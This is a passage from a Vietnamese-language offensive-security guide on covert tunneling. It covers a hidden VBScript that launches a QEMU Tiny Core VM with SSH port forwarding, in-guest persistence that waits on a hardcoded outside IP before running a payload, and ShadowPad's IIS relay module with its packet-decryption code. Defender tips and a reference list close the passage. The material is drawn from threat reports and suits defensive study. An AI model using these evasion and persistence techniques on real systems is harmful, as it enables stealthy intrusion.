
• Lệnh trên khởi chạy máy khách **Tiny Core Linux** với 256 MiB bộ nhớ máy khách và một ảnh đĩa qcow2; ảnh đĩa này không phải là đĩa nằm trong RAM.
• Cổng **2222/tcp** trên máy chủ Windows được chuyển tiếp trong suốt đến **22/tcp** bên trong máy khách.  
• Theo góc nhìn của kẻ tấn công, mục tiêu chỉ đơn giản là mở cổng 2222; mọi gói tin đến cổng này đều được máy chủ SSH đang chạy trong máy ảo xử lý.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Khởi chạy kín đáo qua VBScript

TrustedSec đã quan sát thấy các lần khởi chạy QEMU do VBS điều khiển và các ảnh Tiny Core trong sự cố được trích dẫn ở trên.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Chạy tập lệnh bằng `cscript.exe //B update.vbs` sẽ ẩn cửa sổ.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Duy trì sự tồn tại bên trong máy khách

Sự cố được trích dẫn mô tả cách duy trì sự tồn tại trong máy khách Tiny Core không lưu trạng thái thông qua `/opt/bootlocal.sh` và `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Thả tải trọng vào `/opt/123.out`  
2. Thêm vào cuối `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Thêm `home/tc` và `opt` vào `/opt/filetool.lst` để tải trọng được đóng gói vào `mydata.tgz` khi tắt máy.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Các lưu ý về phép đo từ xa

• Máy chủ vẫn để lộ tiến trình QEMU, ảnh qcow2 và mọi trình lắng nghe được chuyển tiếp từ máy chủ.
• Công cụ quét tiến trình chỉ trên máy chủ có thể không kiểm tra các tiến trình của máy khách, nhưng ảo hóa không đảm bảo khả năng né tránh; dữ liệu đo từ xa về mạng, QEMU và ảnh đĩa vẫn có thể làm lộ hoạt động này.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Mẹo dành cho người phòng thủ

• Cảnh báo khi phát hiện **các tệp nhị phân QEMU/VirtualBox/KVM bất thường** trong các đường dẫn mà người dùng có quyền ghi.  
• Chặn các kết nối đi ra bắt nguồn từ `qemu-system*.exe`.  
• Tìm các cổng lắng nghe hiếm gặp (2222, 10022, …) bắt đầu liên kết ngay sau khi QEMU được khởi chạy.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Các nút chuyển tiếp IIS/HTTP.sys thông qua `HttpAddUrl` (ShadowPad)

Check Point mô tả mô-đun IIS của ShadowPad biến các máy chủ web biên bị xâm nhập thành các nút cửa hậu và chuyển tiếp bằng cách liên kết các tiền tố URL thông qua `HttpAddUrl`.<sup>[[3]](#references)</sup>

Báo cáo tương tự trình bày chi tiết các giá trị mặc định, trình lắng nghe ký tự đại diện, giải mã gói tin, hàng đợi chuyển tiếp và dữ liệu đo từ xa gỡ lỗi được tóm tắt bên dưới.<sup>[[3]](#references)</sup>

* **Các giá trị cấu hình mặc định** – nếu cấu hình JSON của mô-đun không có giá trị, mô-đun sẽ dùng các giá trị mặc định IIS có vẻ hợp lý (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Nhờ vậy, IIS sẽ trả lời lưu lượng bình thường với thương hiệu phù hợp.
* **Chặn bắt ký tự đại diện** – nhà vận hành cung cấp danh sách tiền tố URL được phân tách bằng dấu chấm phẩy (ký tự đại diện trong máy chủ + đường dẫn). Mô-đun gọi `HttpAddUrl` cho từng mục, khiến HTTP.sys định tuyến các yêu cầu khớp đến trình xử lý độc hại; các yêu cầu không khớp sẽ được chuyển về cách xử lý IIS thông thường.
* **Gói tin đầu tiên được mã hóa** – hai byte đầu tiên của phần thân yêu cầu chứa giá trị khởi tạo cho một PRNG 32 bit tùy chỉnh. Mỗi byte tiếp theo được XOR với luồng khóa được tạo ra trước khi phân tích cú pháp giao thức:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Điều phối chuyển tiếp** – mô-đun duy trì hai danh sách: “máy chủ” (nút thượng nguồn) và “máy khách” (implant hạ nguồn). Các mục sẽ bị xóa nếu không nhận được tín hiệu heartbeat trong khoảng 30 giây. Khi cả hai danh sách đều không rỗng, mô-đun ghép máy chủ khỏe mạnh đầu tiên với máy khách khỏe mạnh đầu tiên, rồi chỉ chuyển tiếp các byte giữa các socket của chúng cho đến khi một bên đóng kết nối.
* **Dữ liệu đo từ xa phục vụ gỡ lỗi** – tính năng ghi nhật ký tùy chọn ghi lại IP nguồn, IP đích và tổng số byte được chuyển tiếp cho mỗi cặp. Các nhà điều tra đã dùng những dấu vết này để dựng lại mạng lưới ShadowPad trải rộng qua nhiều nạn nhân.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Các công cụ khác cần xem xét

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Ẩn mình trong bóng tối: Đường hầm bí mật thông qua ảo hóa QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Trước ToolShell: Khám phá các hoạt động tống tiền bằng mã độc trước đây của Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Bên trong Ink Dragon: Hé lộ mạng lưới chuyển tiếp và hoạt động bên trong của một chiến dịch tấn công bí mật](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Tệp README của Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Hướng dẫn tham khảo Nmap: Vượt qua các hạn chế của tường lửa/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Tài liệu hướng dẫn ssh của OpenBSD](https://man.openbsd.org/ssh)
- [7] [Tài liệu hướng dẫn sshd_config của OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Ghi chú phát hành OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [Tệp README của sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Chuyển hướng trong Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Tài liệu mô-đun socks_proxy của Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Tài liệu mô-đun autoroute của Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: Proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Chuyển tiếp cổng ngược](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [Tệp README của reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Tệp README của Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Hướng dẫn bắt đầu nhanh Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Bộ lắng nghe của Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Localhost của Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [tài liệu hướng dẫn socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [tài liệu hướng dẫn PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [các tùy chọn dòng lệnh PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [lệnh portproxy của giao diện netsh Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [tài liệu Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [Quy tắc chuyển tiếp qua proxy của Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [tài liệu hướng dẫn OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README iodine](https://code.kryo.se/iodine/README.html)
- [32] [README dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Tên miền - Triển khai và đặc tả](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [CLI của ngrok Agent](https://ngrok.com/docs/agent/cli)
- [40] [Giao diện kiểm tra web của ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [máy chủ ảo ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [Cấu hình ngrok Agent phiên bản 2](https://ngrok.com/docs/agent/config/v2)
- [43] [Tổng quan về Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Tham số máy chủ gốc của Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Thiết lập Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Tệp cấu hình Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Tham số chạy Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Khái niệm về frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Cổng SSH Tunnel của frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Tài liệu mạng QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [Tệp README của wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Kho mã nguồn BOFScale của NetSPI](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: Tailnet được CDN đứng trước từ BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Lệnh CLI của Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer và đường hầm](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - Cửa hậu Linux ClingSTUN lạm dụng hạ tầng STUN công khai](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Tiện ích duyệt phiên cho NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Yêu cầu về hành vi NAT đối với UDP unicast](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tệp README của Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Mã độc Kothamine sử dụng tailcat của Tailscale để né tránh phát hiện mạng](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Tệp README của Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Cấu hình Yggdrasil: kết nối với các peer](https://yggdrasil-network.github.io/configuration.html)
- [66] [Câu hỏi thường gặp về Yggdrasil: tính ẩn danh và kết nối ngang hàng](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: Cửa hậu MythicRatatoskr tích hợp Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Không phải thứ gì lấp lánh cũng là vàng](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
